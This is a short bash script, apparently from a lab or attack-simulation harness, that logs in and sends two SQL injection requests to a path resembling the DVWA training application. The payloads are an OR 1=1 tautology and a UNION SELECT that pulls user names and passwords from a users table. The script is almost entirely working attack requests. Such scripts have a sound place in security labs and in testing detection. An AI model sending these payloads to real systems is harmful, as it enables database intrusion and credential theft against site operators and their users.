#!/usr/bin/env bash
set -euo pipefail

source "$(dirname "$0")/lib.sh"
attack_login

echo "[+] SQL injection"
# 1' OR '1'='1
hit "OR 1=1" "${ATTACK_BASE_URL}/vulnerabilities/sqli/?id=1%27%20OR%20%271%27%3D%271&Submit=Submit"
# 1' UNION SELECT user,password FROM users-- -
hit "UNION SELECT" "${ATTACK_BASE_URL}/vulnerabilities/sqli/?id=1%27%20UNION%20SELECT%20user,password%20FROM%20users--%20-&Submit=Submit"
